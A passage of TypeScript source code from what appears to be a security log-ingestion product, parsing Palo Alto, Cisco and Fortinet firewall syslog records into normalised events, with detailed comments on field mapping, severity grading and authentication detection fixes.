      || (fields[2] && !/^\d{6,}$/.test(fields[2].trim()) ? fields[2] : undefined),
    fields: {
      ...(fields[2]?.trim() ? { deviceSerial: fields[2].trim().slice(0, 64) } : {}),
      ...(panThreat ? { threatName: panThreat.slice(0, 200) } : {}),
      ...(panSev ? { statedSeverity: panSev } : {}),
      ...(panMiscIsUrl ? { requestUrl: panMisc.slice(0, 500) } : {}),
      ...(panMiscFile ? { fileName: panMiscFile.slice(0, 300) } : {}),
      // The rule (column 11) and the source port (24) on every TRAFFIC and
      // THREAT record — both layouts agree there — and on a TRAFFIC record the
      // byte counters (31 bytes, 32 sent, 33 received) and the elapsed seconds
      // (36). On a THREAT record column 31 is `misc`, so none of those four. The
      // JSON PAN-OS record landed all of these; the CSV line emitted none.
      ...((logType === "TRAFFIC" || logType === "THREAT") && fields[11]?.trim() ? { rule_name: fields[11].trim().slice(0, 120) } : {}),
      ...((logType === "TRAFFIC" || logType === "THREAT") && /^\d{1,5}$/.test(fields[24]?.trim() ?? "") ? { src_port: Number(fields[24].trim()) } : {}),
      ...(logType === "TRAFFIC" && /^\d+$/.test(fields[31]?.trim() ?? "") ? { bytes: Number(fields[31].trim()) } : {}),
      ...(logType === "TRAFFIC" && /^\d+$/.test(fields[32]?.trim() ?? "") ? { bytes_sent: Number(fields[32].trim()) } : {}),
      ...(logType === "TRAFFIC" && /^\d+$/.test(fields[33]?.trim() ?? "") ? { bytes_received: Number(fields[33].trim()) } : {}),
      ...(logType === "TRAFFIC" && /^\d+$/.test(fields[36]?.trim() ?? "") ? { elapsed: Number(fields[36].trim()) } : {}),
    },
    rawLine: line,
    parserUsed: "paloalto",
  };

  switch (logType) {
    case "TRAFFIC":
    case "THREAT": {
      // PAN-OS grades every THREAT record itself — critical / high / medium /
      // low / informational — and that grade was already being parsed, validated
      // against the vendor's own vocabulary and written to `fields.statedSeverity`
      // a few lines above. It was then ignored here: EVERY threat log came out
      // `error`. url-filtering and benign WildFire verdicts are THREAT records and
      // are the highest-volume thing a Palo Alto firewall emits, so a user reading
      // a news site was graded identically to a blocked Struts RCE. Four of the
      // seven PAN-OS THREAT records in the corpus are marked `informational`.
      //
      // Deliberately NOT normalizeLevel(): that maps `high` to warn, which would
      // DEMOTE a serious exploit attempt below where it sits today. The vendor's
      // five levels are folded onto the product's four so that nothing PAN-OS
      // calls high or worse can drop below `error`, and an unreadable or absent
      // severity column keeps the old behaviour rather than being assumed benign.
      const level = logType !== "THREAT" ? "info"
        : panSev === "informational" ? "info"
        : panSev === "low" || panSev === "medium" ? "warn"
        : "error";
      const category = logType === "THREAT" ? "threat" : "firewall";
      // Real PAN-OS TRAFFIC/THREAT records have 50+ fields; the fixed-column
      // reads below index up to fields[30]. A shorter record (custom HTTP
      // payload format, truncation) is still certainly PAN-OS — type/subtype
      // matched in position — so claim it conservatively instead of dropping
      // to the generic parsers: src/dst from the leading IP columns when they
      // validate, everything positional past that left empty.
      if (fields.length < 31) {
        const ips = extractIPs(line);
        return {
          ...base, level, category,
          sourceIp: safeIp(fields[7]) ?? safeIp(ips[0]),
          destinationIp: safeIp(fields[8]) ?? safeIp(ips[1]),
          user: safeUser(fields[12]),
          action: subType || undefined,
        };
      }
      return {
        ...base, level, category,
        sourceIp: safeIp(fields[7]),
        destinationIp: safeIp(fields[8]),
        // v13 QA #8: Palo Alto port field can carry the int32-max sentinel
        // (2147483648) which overflows the PG `integer` column and aborts the
        // whole batch insert. safePort clamps to valid 0..65535 or returns
        // undefined for anything outside.
        port: safePort(fields[25]),
        protocol: safeProto(fields[29]),
        action: fields[30] || subType,
        user: safeUser(fields[12]),
      };
    }
    case "SYSTEM": {
      // FUTURE,recv,serial,SYSTEM,subtype,FUTURE,gen_time,vsys(7),event id(8),
      // object(9),FUTURE,FUTURE,module(12),severity(13),description(14)
      // SYSTEM logs don't use the TRAFFIC/THREAT column layout, and the
      // description IS the event — "failed authentication for user 'admin'.
      // Reason: … From: 203.0.113.7." — while the message kept only the device
      // name. The account is quoted there, which the bare-word scan missed, so
      // a password-guessing run against the firewall's own admin login had no
      // user and the action "auth".
      const eventId = (fields[8] ?? "").trim();
      const desc = (fields[14] ?? "").trim();
      const sev = (fields[13] ?? "").trim().toLowerCase();
      const failed = /^auth-fail$/i.test(eventId) || /\bfailed authentication\b|\bauthentication failed\b/i.test(desc);
      const ok = /^auth-success$/i.test(eventId) || /\bauthenticated for user\b|\bsuccessfully authenticated\b/i.test(desc);
      return {
        ...base,
        ...(desc ? { message: `PAN-OS SYSTEM/${subType}${eventId ? ` ${eventId}` : ""}: ${desc.slice(0, 500)}` } : {}),
        level: sev === "critical" || sev === "high" ? "error" : sev === "informational" || sev === "low" ? (failed ? "warn" : "info") : "warn",
        category: failed || ok ? "authentication" : "system",
        sourceIp: safeIp(desc.match(/\bFrom:\s*((?:\d{1,3}\.){3}\d{1,3})/)?.[1]) ?? safeIp(extractIPs(line)[0]),
        action: failed ? "login_failed" : ok ? "login" : eventId || subType || undefined,
        user: safeUser(desc.match(/\buser\s+'([^']+)'/i)?.[1] ?? line.match(/\buser\s+([A-Za-z0-9._\\@\-]+)/i)?.[1]),
        ...(failed || ok ? { fields: { outcome: failed ? "failure" : "success" } } : {}),
      };
    }
    case "CONFIG":
      // FUTURE,recv,serial,CONFIG,subtype,FUTURE,gen_time,host(7),vsys(8),
      // command(9),admin(10),client(11),result(12),config-path(13),…
      return {
        ...base,
        // Who changed what: command, administrator, client, result, path. The
        // message kept the device name and nothing else, so a deleted security
        // rule read "PAN-OS CONFIG/0: PA-3220".
        message: `PAN-OS CONFIG ${fields[9] || "change"} by ${fields[10] || "unknown"}${fields[11] ? ` via ${fields[11]}` : ""}: ${(fields[13] ?? "").slice(0, 400)}${fields[12] ? ` [${fields[12]}]` : ""}`.replace(/\s+/g, " ").trim(),
        ...((fields[13] ?? "").trim() ? { fields: { configPath: fields[13].trim().slice(0, 400), ...(fields[12] ? { outcome: /fail/i.test(fields[12]) ? "failure" : "success" } : {}) } } : {}),
        level: /fail/i.test(fields[12] ?? "") ? "warn" : "info",
        category: "audit",
        sourceIp: safeIp(fields[7]) ?? safeIp(extractIPs(line)[0]),
        action: fields[9] || subType || "config-change",
        user: safeUser(fields[10]),
      };
    case "AUTHENTICATION":
      // FUTURE,recv,serial,AUTHENTICATION,subtype,FUTURE,gen_time,vsys(7),
      // ip(8),user(9),normalize-user(10),object(11),authpolicy(12),…
      return {
        ...base,
        level: /,(?:fail(?:ed|ure)?|deny|denied|reject(?:ed)?),/i.test(line) ? "warn" : "info",
        category: "authentication",
        sourceIp: safeIp(fields[8]) ?? safeIp(extractIPs(line)[0]),
        action: subType || "auth",
        user: safeUser(fields[9]),
      };
    case "HIPMATCH":
    case "HIP-MATCH":
      // FUTURE,recv,serial,HIP-MATCH,subtype,FUTURE,gen_time,user(7),vsys(8),
      // machine(9),os(10),src-ip(11),…
      return {
        ...base,
        level: "info", category: "endpoint",
        sourceIp: safeIp(fields[11]) ?? safeIp(extractIPs(line)[0]),
        action: subType || "hip-match",
        user: safeUser(fields[7]),
      };
    case "CORRELATION":
      // A correlation record is the firewall's own multi-event threat verdict:
      // FUTURE,recv,serial,CORRELATION,content-type,FUTURE,gen_time,src-ip(7),
      // user(8),vsys(9),category(10),severity(11),…
      return {
        ...base,
        level: "error", category: "threat",
        sourceIp: safeIp(fields[7]) ?? safeIp(extractIPs(line)[0]),
        action: subType || "correlation",
        user: safeUser(fields[8]),
      };
    case "USERID":
      // FUTURE,recv,serial,USERID,subtype,FUTURE,gen_time,vsys(7),source ip(8),
      // user(9),data source name(10),event id(11),repeat,timeout,…,data source,
      // data source type — the order Palo Alto documents. The type was missing
      // from the list above, so the record that ties a user to an address (the
      // one every other PAN log's `srcuser` depends on) was not a PAN-OS record
      // at all and reached the generic reader.
      return {
        ...base,
        message: `PAN-OS USERID/${subType}: ${fields[9] || "unknown"} ↔ ${fields[8] || "?"}${fields[10] ? ` via ${fields[10]}` : ""}`,
        level: "info", category: "identity",
        sourceIp: safeIp(fields[8]) ?? safeIp(extractIPs(line)[0]),
        user: safeUser(fields[9]),
        action: subType || "userid",
        ...(fields[10] ? { fields: { dataSource: fields[10].slice(0, 128), ...(fields[11] ? { userIdEvent: fields[11].slice(0, 64) } : {}) } } : {}),
      };
    case "IPTAG":
      // FUTURE,recv,serial,IPTAG,subtype,FUTURE,gen_time,vsys(7),src-ip(8),tag…
      return {
        ...base,
        level: "info", category: "identity",
        sourceIp: safeIp(fields[8]) ?? safeIp(extractIPs(line)[0]),
        action: subType || "iptag",
      };
    default: {
      // DECRYPTION / TUNNEL / GTP / SCTP share the TRAFFIC-style prefix:
      // src(7), dst(8), rule(11), user(12); deeper columns diverge by type and
      // firmware, so only the guarded positional reads are trusted.
      const ips = extractIPs(line);
      return {
        ...base,
        level: "info",
        category: logType === "DECRYPTION" ? "encrypted_traffic" : "network",
        sourceIp: safeIp(fields[7]) ?? safeIp(ips[0]),
        destinationIp: safeIp(fields[8]) ?? safeIp(ips[1]),
        port: safePort(fields[25]),
        protocol: safeProto(fields[29]),
        action: subType || logType.toLowerCase(),
        user: safeUser(fields[12]),
      };
    }
  }
}

// ══════════════════════════════════════════════════════════════════════════════
// 13. Cisco IOS/ASA/Firepower Syslog
// ══════════════════════════════════════════════════════════════════════════════

// `failed` in Cisco's verdict column means an ATTEMPT BY A PRINCIPAL was
// refused. Cisco also uses the same word for hardware and link state — a fan
// module, an optic, a supervisor, an interface going down — and those matched
// too, so every flapping port and dead PSU landed in the column an analyst
// counts to find rejected credentials. The noun and the verb are often several
// words apart ("Fan module 2 failed", "Interface Ethernet1/12 is down (Link
// failure)"), so this looks for a hardware noun near a fail token in either
// order rather than requiring them adjacent.
const _CISCO_HW_NOUN = "link|interface|ethernet|port-channel|fan|fanmod|power|psu|supply|module|linecard|sensor|temperature|thermal|disk|flash|memory|hardware|transceiver|sfp|qsfp|optic|card|supervisor|fabric|stack|crc|checksum|clock|oir";
const _CISCO_HW_NEAR_FAIL = new RegExp(
  `\\b(?:${_CISCO_HW_NOUN})\\b[^.;]{0,32}?\\bfail(?:ed|ure|s)?\\b`
  + `|\\bfail(?:ed|ure|s)?\\b[^.;]{0,32}?\\b(?:${_CISCO_HW_NOUN})\\b`, "i");
export function _ciscoHardwareFailure(msg: string): boolean {
  return _CISCO_HW_NEAR_FAIL.test(msg);
}

export function parseCiscoSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // Real format is %FACILITY-SEVERITY-MNEMONIC: ... where MNEMONIC is a
  // text identifier (BGP, OSPF, LINK, LOGIN, NOTIFICATION, etc.) — not a
  // digit. The old regex only matched all-digit mnemonics (%ASA-4-106023)
  // and missed the routing/auth families entirely (%BGP-3-NOTIFICATION,
  // %SEC-6-IPACCESSLOGP, ...). Accept word OR digits.
  const m = line.match(/%(\w+)-(\d)-([\w_]+):\s*(.*)/);
  if (!m) return null;
  // ASA connection lines ("Built/Teardown … for outside:IP/port to inside:IP/port")
  // have a DEDICATED parser (parseCiscoASASyslog) that extracts src AND dst from
  // the directional "for …/to …" pairs. This generic facility parser claimed them
  // first and used positional extractIPs, which picked the parenthesized repeat of
  // the SOURCE ip as the destination (dst=src, port=src-port). Decline just that
  // shape — AAA/WebVPN/%ASA auth lines stay here for their user extraction.
  if (/%ASA-\d-\d{6}/.test(line) && /\bfor\s+\w+:[\d.]+\/\d+.*\bto\s+\w+:[\d.]+\/\d+/i.test(line)) return null;
  // Same split for FTD intrusion/malware events (430001–430006): they have a
  // DEDICATED parser (parseCiscoFTD) that reads the SourceIP=/DestinationIP=
  // pairs and files them under "ids"/"malware". This generic parser claimed
  // them first and filed an IPS detection under plain "network", where no
  // intrusion dashboard or category-scoped rule ever looks.
  if (/%FTD-\d-43000[1-6]\b/i.test(line)) return null;
  // Arista EOS emits the SAME `%FACILITY-severity-MNEMONIC` shape as IOS, and
  // this parser runs first — so an Arista switch was reported as Cisco, with
  // `source: cisco-mlag`. MLAG is Arista's terminology (Cisco's equivalent is
  // vPC), as are VXLAN-CONTROLLER and ZTP mnemonics, so those identify the
  // vendor even when the line never says "Arista".
  if (/\bArista\b/i.test(line) || /%(?:MLAG|VXLAN|ZTP|LAUNCHER|SUPERVISOR)-\d-/i.test(line)) return null;

  const severityNum = parseInt(m[2]);
  const facility = m[1].toUpperCase();
  const mnemonic = m[3].toUpperCase();
  // Category heuristics by facility/mnemonic family.
  let category = "network";
  if (/^(SEC|AAA|AUTH|LOGIN|SSH)/.test(facility) || /AUTH|LOGIN|PASSWORD/.test(mnemonic)) category = "authentication";
  // ASA numbered auth/VPN messages carry no AUTH mnemonic — 611102 is
  // "User authentication failed" and 113019 a VPN session teardown — so they were
  // filed under generic "network" and an auth failure was levelled info.
  else if (/\bUser authentication (?:failed|succeeded)\b/i.test(m[4])
           || /\bAuthentication (?:failed|rejected)\b/i.test(m[4])) category = "authentication";
  else if (/\bSession (?:disconnected|started|terminated)\b/i.test(m[4])
           && /\bGroup\s*=|\bSession Type:/i.test(m[4])) category = "vpn";
  else if (/^(BGP|OSPF|EIGRP|ISIS|RIP)/.test(facility)) category = "routing";
  else if (/^(LINK|LINE|ETHER|IF|PORT)/.test(facility)) category = "network_link";
  else if (/deny|drop|teardown/i.test(m[4])) category = "firewall";

  const msg = m[4];
  // Username shapes across the ASA/FTD/IOS families:
  //   ASA WebVPN/AnyConnect:  User <jsmith>
  //   IOS SEC_LOGIN:          [user: admin]
  //   ASA AAA (113005):       user = bwhite
  //   IOS SYS-5-CONFIG_I:     Configured from console by netadmin on vty0
  const user = msg.match(/\bUser\s*<([^>]+)>/i)?.[1]
    ?? msg.match(/\bUser\s+'([^']+)'/)?.[1]
    ?? msg.match(/\[user:\s*([^\]]+)\]/i)?.[1]
    ?? msg.match(/\buser\s*=\s*([\w.@\\-]+)/i)?.[1]
    ?? msg.match(/\bby\s+([\w.@\\-]+)\s+on\s+(?:console|vty|tty)/i)?.[1]
    // Shapes that were missing, each of which is the ONLY identity on its line:
    //   ASA 611102  "User authentication failed: IP address: x, Uname: jdoe"
    //   ASA 113019  "Group = VPN-Users, Username = jdoe, IP = x"
    //   NX-OS       "Configured from vty by netadmin on 10.0.0.99@pts/0"
    //   IOS AAA     "Attempting AAA authentication for user jdoe from 10.0.0.99 failed"
    // Without them a VPN disconnect, a switch config change and an AAA failure all
    // recorded the event but not WHO did it — the one field an investigation needs.
    ?? msg.match(/\bUname:\s*([\w.@\\-]+)/i)?.[1]
    ?? msg.match(/\bUsername\s*=\s*([\w.@\\-]+)/i)?.[1]
    ?? msg.match(/\bby\s+([\w.@\\-]+)\s+on\s+[\d.]+@/i)?.[1]
    ?? msg.match(/\bfor\s+user\s+([\w.@\\-]+)/i)?.[1];
  // ASA AnyConnect/AAA lines name the client IP explicitly ("IP <x.x.x.x>",
  // "user IP = x.x.x.x") — prefer it over the first IP on the line, which
  // can be the AAA server or a local interface.
  const clientIp = msg.match(/\buser\s+IP\s*=?\s*<?(\d{1,3}(?:\.\d{1,3}){3})>?/i)?.[1]
    ?? msg.match(/\bIP\s*<(\d{1,3}(?:\.\d{1,3}){3})>/i)?.[1];
  // Protocol/port shapes: FTD structured "Protocol: tcp ... SrcPort: 55112",
  // ASA "outside:1.2.3.4/443", IOS ACL "1.2.3.4(443)".
  const protocol = msg.match(/\bProtocol:\s*(\w+)/i)?.[1]?.toLowerCase()
    ?? msg.match(/\b(TCP|UDP|ICMP|ICMPV6|GRE|ESP|AH|SCTP)\b/i)?.[1]?.toLowerCase();
  // DstPort BEFORE SrcPort: FTD structured lines list "SrcPort: N, DstPort: M"
  // and the old (?:Src|Dst) alternation matched whichever came FIRST in the
  // text — storing the ephemeral client port as the event's port instead of
  // the service port every detection rule pivots on (445, 3389, …).
  // `src <if>:<ip>/<port> dst <if>:<ip>/<port>` (106023, 106100, 710003): the
  // port a firewall event is ABOUT is the destination's. The first "/port" on
  // the line is the SOURCE's, an ephemeral number — a denied SMB connection
  // came out as port 51234 and no rule on port 445 could see it.
  const port = safePort(msg.match(/\bdst\s+[\w.-]+:\d{1,3}(?:\.\d{1,3}){3}\/(\d{1,5})/i)?.[1]
    ?? msg.match(/\d{1,3}(?:\.\d{1,3}){3}\/(\d{1,5})/)?.[1]
    // IOS access-list logging writes `src(sport) -> dst(dport)`; the first
    // parenthesised number is the SOURCE port.
    ?? msg.match(/->\s*\d{1,3}(?:\.\d{1,3}){3}\((\d{1,5})\)/)?.[1]
    ?? msg.match(/\d{1,3}(?:\.\d{1,3}){3}\((\d{1,5})\)/)?.[1]
    ?? msg.match(/\bDstPort:\s*(\d{1,5})/i)?.[1]
    ?? msg.match(/\bSrcPort:\s*(\d{1,5})/i)?.[1]);
  const action = /\bden(?:y|ied)\b|\bdrop|\breject|\bblock(?:ed)?\b/i.test(msg) ? "blocked"
    : /\bteardown\b|\bterminat/i.test(msg) ? "teardown"
    : /\bpermit|\ballow(?:ed)?\b|\bbuilt\b|\bbuild\b|\baccept/i.test(msg) ? "allowed"
    // `failed` is a verdict about an ATTEMPT BY A PRINCIPAL. A bare `fail`
    // token is not: NX-OS reports an interface going down as
    // `%ETHPORT-5-IF_DOWN_LINK_FAILURE: Interface Ethernet1/12 is down (Link
    // failure)`, and that matched, so every flapping optic, dead fan and
    // reloaded module landed in the same verdict column as a rejected
    // credential. An analyst counting `action=failed` to find authentication
    // failures counted the cabling. Hardware and link state are excluded by
    // name; everything else the branch used to catch is unchanged.
    : (/\bfail(?:ed|ure|s)?\b/i.test(msg) && !_ciscoHardwareFailure(msg))
      ? "failed"
    : undefined;

  // Message ids whose meaning the keyword scan gets wrong.
  //   111008 / 111009 / 111010  an administrator ran a command. The command's
  //     own words decided the verdict: `no access-list … deny ip any any` was
  //     filed as a BLOCKED firewall event with no user.
  //   113004 / 113005  AAA authentication accepted / rejected.
  //   722051  an AnyConnect session was given its address.
  const asaId = facility === "ASA" || facility === "FTD" || facility === "PIX" ? mnemonic : "";
  if (/^11100[89]$|^111010$/.test(asaId)) {
    // Current releases: User 'admin' executed the 'cmd' command.
    // Older ones (PIX / ASA 8.0):  User admin executed the command cmd
    const cmd = msg.match(/executed (?:the )?'(.+)'(?: command)?\.?\s*$/)?.[1]
      ?? msg.match(/executed the command\s+(.+?)\s*$/)?.[1];
    return {
      timestamp: new Date(),
      source: `cisco-${facility.toLowerCase()}`,
      level: severityNum <= 3 ? "error" : /^(?:no |clear |write erase|reload|erase )|\b(?:aaa|username|access-list|crypto|logging)\b/i.test(cmd ?? "") ? "warn" : "info",
      category: "audit",
      message: msg,
      sourceIp: safeIp(msg.match(/\bfrom IP\s+([0-9a-fA-F.:]+)/i)?.[1]),
      user: safeUser(user ?? msg.match(/^User\s+(\S+)\s+executed\b/)?.[1]),
      action: "command",
      ...(cmd ? { fields: { command: cmd.slice(0, 400) } } : {}),
      rawLine: line,
      parserUsed: "cisco",
    };
  }
  // Cisco's message reference: 113004 is "AAA user <authentication|authorization>
  // Successful", 113005 the same pair "Rejected" (remote server), 113015
  // "authentication Rejected … local database", and 716039 "Authentication:
  // rejected" for a WebVPN session. Only the AUTHENTICATION forms are logins;
  // an authorization rejection is a permission refusal for someone already in.
  const asaIsAuthz = /\bAAA user authorization\b/i.test(msg);
  const asaAuth = asaIsAuthz ? undefined
    : asaId === "113004" ? "login"
    : asaId === "113005" || asaId === "113015" ? "login_failed"
    : asaId === "716039" && /Authentication:\s*rejected/i.test(msg) ? "login_failed"
    : undefined;
  const asaVpnAssign = asaId === "722051" ? msg.match(/IPv4 Address\s*<(\d{1,3}(?:\.\d{1,3}){3})>/i)?.[1] : undefined;
  // IOS: an access-list hit is the SEC facility but it is packet filtering,
  // SEC_LOGIN states the login outcome in its mnemonic, and CONFIG_I is the
  // record of someone changing the running configuration.
  const iosAuth = facility === "SEC_LOGIN" ? (mnemonic === "LOGIN_FAILED" ? "login_failed" : mnemonic === "LOGIN_SUCCESS" ? "login" : undefined) : undefined;
  const iosConfig = facility === "SYS" && mnemonic === "CONFIG_I";
  if (facility === "SEC" && /^IPACCESSLOG/.test(mnemonic)) category = "firewall";
  if (iosConfig) category = "audit";
  const iosStamp = line.match(/(?:^|[\s:*])([A-Z][a-z]{2}\s+\d{1,2}\s+(?:\d{4}\s+)?\d{2}:\d{2}:\d{2})(?:\.\d+)?(?:\s+(?:UTC|GMT))?:\s+%/)?.[1];
  const iosTime = iosStamp ? _parseRfc3164Utc(iosStamp) : undefined;
  if (asaAuth) category = "authentication";
  if (asaIsAuthz && /^11300[45]$/.test(asaId)) category = "authorization";
  if (asaId === "722051") category = "vpn";

  return {
    ...(asaAuth ? { fields: { outcome: asaAuth === "login" ? "success" : "failure" } }
      : asaVpnAssign ? { fields: { assignedIp: asaVpnAssign, ...(msg.match(/Group\s*<([^>]+)>/)?.[1] ? { vpnGroup: msg.match(/Group\s*<([^>]+)>/)![1].slice(0, 128) } : {}) } }
      : {}),
    timestamp: iosTime && !isNaN(iosTime.getTime()) ? iosTime : new Date(),
    source: `cisco-${facility.toLowerCase()}`,
    // Cisco stamps %ASA-6-611102 ("User authentication failed") at severity 6, so
    // the severity number alone filed a REJECTED CREDENTIAL at level "info" —
    // below every alerting and dashboard threshold. A failed or blocked
    // authentication is a security event whatever severity the device chose.
    level: severityNum <= 3 ? "error"
      : severityNum <= 5 ? "warn"
      : (category === "authentication" && (action === "failed" || action === "blocked")) ? "warn"
      : "info",
    category,
    message: msg,
    sourceIp: safeIp(clientIp ?? extractIPs(msg)[0]),
    destinationIp: safeIp(clientIp ? undefined : extractIPs(msg)[1]),
    protocol: safeProto(protocol),
    port: safePort(port),
    user: safeUser(user),
    action: asaAuth ?? iosAuth ?? (iosConfig ? "config_change" : asaId === "722051" ? "vpn_address_assigned" : action),
    rawLine: line,
    parserUsed: "cisco",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 14. Fortinet (ALL PRODUCTS — unified KV format)
//     FortiGate, FortiWeb, FortiMail, FortiSandbox, FortiEDR/XDR, FortiClient,
//     FortiAnalyzer, FortiAuthenticator, FortiNAC, FortiProxy, FortiADC,
//     FortiDLP, FortiNDR, FortiDeceptor, FortiSwitch, FortiAP
//
//     All Fortinet products share the same key=value syslog format:
//       date=YYYY-MM-DD time=HH:MM:SS devname="..." devid="..." logid="..." type="..." subtype="..."
//     Product is identified by devid prefix, devname, or logid range.
// ══════════════════════════════════════════════════════════════════════════════

// Map Fortinet logid prefixes and type/subtype to security categories
export const FORTINET_CATEGORIES: Record<string, string> = {
  "traffic": "firewall", "utm": "threat", "event": "system", "anomaly": "ids",
  "virus": "malware", "webfilter": "web_filtering", "ips": "ids", "appctrl": "application_control",
  "dlp": "data_loss_prevention", "emailfilter": "email_security", "waf": "waf",
  "dns": "dns_security", "ssh": "encrypted_traffic", "ssl": "encrypted_traffic",
  "voip": "voip", "gtp": "mobile_security", "icap": "content_inspection",
  "attack": "waf", "spam": "email_security",
  "history": "email_security", "encrypt": "email_security",
  "malware": "malware", "sandbox": "sandbox", "filefilter": "file_security",
  "authentication": "authentication", "endpoint": "edr",
  // `type=event` covers several very different subtypes, and any subtype missing
  // from this map fell back to the TYPE — so every SSL-VPN and IPsec event, including
  // ssl-login-fail, was filed under "system" rather than vpn/authentication and was
  // invisible to VPN and credential-stuffing content.
  "vpn": "vpn", "user": "authentication", "wireless": "network",
  "ha": "system", "router": "network", "sdwan": "network", "wad": "proxy",
  "security-rating": "compliance",
};

export function parseFortinet(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!line.includes("logid=") && !line.includes("devname=") && !line.includes("devid=")) return null;

  const fields: Record<string, string> = {};
  const kvRe = /(\w+)=(?:"([^"]*)"|(\S+))/g;
  let kv;
  while ((kv = kvRe.exec(line)) !== null) {
    fields[kv[1]] = kv[2] || kv[3];
  }

  if (!fields.type && !fields.logid && !fields.devname) return null;

  // Identify which Fortinet product by devid prefix or devname pattern
  const devid = (fields.devid || "").toUpperCase();
  const devname = (fields.devname || "").toLowerCase();
  const type = (fields.type || "").toLowerCase();
  const subtype = (fields.subtype || "").toLowerCase();

  let product = "fortigate"; // default
  if (devid.startsWith("FW") || devname.includes("fortiweb") || type === "attack" || subtype === "waf") product = "fortiweb";
  else if (devid.startsWith("FE") || devname.includes("fortimail") || /spam|emailfilter|history|encrypt/.test(type)) product = "fortimail";
  else if (devid.startsWith("FSA") || devname.includes("fortisandbox") || type === "malware" || type === "sandbox") product = "fortisandbox";
  else if (devname.includes("fortiedr") || devname.includes("fortixdr") || type === "endpoint") product = "fortiedr";
  else if (devname.includes("forticlient") || devid.startsWith("FCT")) product = "forticlient";
  else if (devname.includes("fortianalyzer") || devid.startsWith("FL")) product = "fortianalyzer";
  else if (devname.includes("fortiauth") || devid.startsWith("FAC") || type === "authentication") product = "fortiauthenticator";
  else if (devname.includes("fortinac")) product = "fortinac";
  else if (devname.includes("fortiproxy") || devid.startsWith("FPX")) product = "fortiproxy";
  else if (devname.includes("fortiadc") || devid.startsWith("FAD")) product = "fortiadc";
  else if (devname.includes("fortindr") || devname.includes("fortideceptor")) product = "fortindr";
  else if (devname.includes("fortiswitch") || devid.startsWith("S")) product = "fortiswitch";
  else if (devname.includes("fortiap") || devid.startsWith("FAP")) product = "fortiap";
  else if (devname.includes("fortidlp") || type === "dlp") product = "fortidlp";

  // An administrator logging in to the firewall is an authentication event,
  // whatever subtype ("system") the firewall files it under.
  const category = type === "event" && /^log(?:in|on|out|off)$/i.test(fields.action || "") && /admin|login|logout/i.test(fields.logdesc || fields.msg || "")
    ? "authentication"
    : FORTINET_CATEGORIES[subtype] || FORTINET_CATEGORIES[type] || "firewall";

  // Severity: Fortinet uses level field or priority
  const level = normalizeLevel(fields.level || fields.severity || fields.pri || "notice");

  // Fortinet's msg= field may be unquoted and contain spaces; re-extract it greedily from the raw line
  const fullMsg = line.match(/\bmsg=(?:"([^"]+)"|(.+?)(?=\s+\w+=|$))/)?.[1]
    ?? line.match(/\bmsg=(?:"([^"]+)"|(.+?)(?=\s+\w+=|$))/)?.[2]
    ?? fields.msg;

  return {
    // FortiOS states its zone in `tz=`, one field along from the date and time
    // this reads, and it was read by nothing — so a FortiGate in Los Angeles
    // logging `tz=-0700` filed its events at the COLLECTOR's local time instead
    // of the firewall's. `new Date("<date> <time>")` with no zone is local by
    // specification; V8 treats the space and `T` forms identically, so appending
    // the suffix is the whole change. A line stating no zone appends "" and
    // behaves exactly as before.
    timestamp: fields.date && fields.time ? vendorTime(`${fields.date} ${fields.time}${_kvZoneSuffix(line)}`) :
               fields.eventtime ? vendorTime(parseInt(fields.eventtime) / 1000000) : new Date(),
    source: product,
    level,
    category,
    // v13 QA #10: when fullMsg/msg= is empty, the previous fallback was
    // `fields.action` alone — so a denied connection would log as just
    // "deny" with no IP / port / policy context, scoring 0 and getting
    // dropped. Compose a descriptive synthetic message from the structured
    // fields so the gate has actual text to score against.
    // …and that fallback was only reached when `msg=` was ABSENT. FortiGate
    // almost always sends one, and on a UTM record it is a generic sentence —
    // "URL belongs to a denied category in policy" — while the specifics sit in
    // their own keys. So a webfilter block of a command-and-control domain
    // named neither the domain nor the category it was blocked under: the
    // message said only that a URL had been denied. Append what the record
    // identifies whenever `msg=` is present, instead of stopping at it.
    message: fullMsg
      ? [fullMsg,
         // On a UTM record `hostname=` is the DESTINATION FQDN, not the device.
         fields.hostname && fields.hostname !== fields.devname ? `host=${fields.hostname}` : "",
         fields.url ? `url=${fields.url}` : "",
         fields.catdesc ? `category=${fields.catdesc}` : "",
         fields.attack || fields.virus || fields.threatname
           ? `threat=${fields.attack || fields.virus || fields.threatname}` : "",
         fields.action ? `action=${fields.action}` : "",
         fields.srcip && fields.dstip
           ? `${fields.srcip} → ${fields.dstip}${fields.dstport ? ":" + fields.dstport : ""}` : "",
         fields.policyid ? `policy=${fields.policyid}` : ""].filter(Boolean).join(" ")
      // THE VPN SUBTYPE HAS NO `msg=`, SO IT LANDS HERE — and this branch named
      // neither the person nor the address. FortiGate writes a VPN event as
      //   type="event" subtype="vpn" logdesc="SSL VPN tunnel up" action="tunnel-up"
      //   user="jdoe" remip=185.220.101.45 tunneltype="ssl-web" group="corp-vpn"
      // where the remote address is `remip=` and NOT `srcip=`, and the description is
      // in `logdesc=`. Measured, that composed to `event/vpn: tunnel-up`: the typed
      // columns were right (sourceIp already reads remip, user already reads user)
      // but the message a responder opens said only that a tunnel came up — not whose,
      // and not from where. For a VPN login that is the entire content of the event.
      : `${type || "fortinet"}/${subtype || "log"}: ${fields.action || "log"}${
            fields.logdesc ? ` ${fields.logdesc}` : ""
         }${
            fields.user || fields.srcuser ? ` user=${fields.user || fields.srcuser}` : ""
         }${
            fields.srcip || fields.src ? ` src=${fields.srcip || fields.src}`
              : fields.remip ? ` src=${fields.remip}` : ""
         }${
            fields.tunneltype ? ` tunnel=${fields.tunneltype}` : ""
         }${
            fields.group ? ` group=${fields.group}` : ""
         }${
            fields.dstip || fields.dst ? ` dst=${fields.dstip || fields.dst}` : ""
         }${
            fields.dstport ? ` port=${fields.dstport}` : ""
         }${
            fields.policyid ? ` policy=${fields.policyid}` : ""
         }${
            fields.attack || fields.virus || fields.threatname ? ` threat=${fields.attack || fields.virus || fields.threatname}` : ""
         }`,
    sourceIp: safeIp(fields.srcip || fields.src || fields.remip || fields.client_ip || fields.remote_ip),
    destinationIp: safeIp(fields.dstip || fields.dst),
    port: safePort(fields.dstport),
    protocol: safeProto(fields.proto || fields.service),
    // An event log states the verb in `action` and the RESULT in `status`:
    // `action="login" status="failed"` is a failed login, and read as "login" it
    // was indistinguishable from a successful one — the brute-force rules, which
    // look for a failure, could not see password guessing against the
    // firewall's own admin interface. (`ssl-login-fail` already says it.)
